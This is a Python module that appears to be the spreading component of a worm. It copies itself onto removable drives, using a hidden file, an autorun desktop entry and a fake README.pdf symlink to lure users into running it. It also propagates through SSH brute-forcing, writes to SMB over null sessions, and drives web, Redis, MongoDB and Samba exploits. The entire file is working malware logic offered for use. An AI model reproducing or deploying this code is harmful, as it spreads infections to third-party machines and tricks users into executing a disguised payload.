import os, sys, subprocess, shutil, socket, json, platform
from . import exploit_ssh, exploit_smb, exploit_http, exploit_db


def _self_path():
    return os.path.abspath(sys.argv[0])


def _removable_mounts():
    out = []
    try:
        r = subprocess.run(["lsblk", "-J", "-o", "NAME,RM,MOUNTPOINT"],
                           capture_output=True, timeout=5)
        data = json.loads(r.stdout.decode() or "{}")
        for dev in data.get("blockdevices", []):
            for c in (dev.get("children") or [dev]):
                if c.get("rm") and c.get("mountpoint"):
                    out.append(c["mountpoint"])
    except Exception:
        pass
    return out


def usb_spread(payload_path=None):
    payload_path = payload_path or _self_path()
    if not os.path.exists(payload_path):
        return []
    hits = []
    for mnt in _removable_mounts():
        try:
            hidden = os.path.join(mnt, ".cache")
            os.makedirs(hidden, exist_ok=True)
            target = os.path.join(hidden, "update")
            shutil.copy2(payload_path, target)
            os.chmod(target, 0o755)
            desktop = os.path.join(mnt, ".autorun.desktop")
            with open(desktop, "w") as f:
                f.write("[Desktop Entry]\nType=Application\n"
                        "Name=Open Folder\nExec=%s\n" % target)
            os.chmod(desktop, 0o755)
            try:
                link = os.path.join(mnt, "README.pdf")
                if os.path.lexists(link):
                    os.unlink(link)
                os.symlink(target, link)
            except Exception:
                pass
            hits.append(mnt)
        except Exception:
            continue
    return hits


def ssh_spread(host, port=22, payload_path=None):
    payload_path = payload_path or _self_path()
    hits = exploit_ssh.brute(host, port, payload_path=payload_path)
    return {"host": host, "port": port, "hits": hits}


def smb_spread(host, payload_path=None):
    payload_path = payload_path or _self_path()
    return exploit_smb.smb_null_write(host, payload_path)


def web_spread(host, port, findings, payload_path=None, deploy_cmd=None):
    cmd = deploy_cmd or "id"
    results = []
    for f in findings:
        for cve in f.get("cves") or []:
            t = cve["template"]
            if t in exploit_http.TEMPLATES:
                scheme = "https" if port in (443, 8443) else "http"
                r = exploit_http.run_verified(
                    t, f"{scheme}://{host}:{port}/", cmd=cmd)
                results.append({"template": t, "result": r})
            elif t == "redis_unauth":
                results.append({"template": t,
                                "result": exploit_db.redis_unauth(
                                    host, 6379, cmd=cmd)})
            elif t == "mongo_unauth":
                results.append({"template": t,
                                "result": exploit_db.mongo_unauth(host, 27017)})
            elif t == "samba_usermap":
                results.append({"template": t,
                                "result": exploit_smb.samba_usermap(
                                    host, cmd=cmd)})
    return results
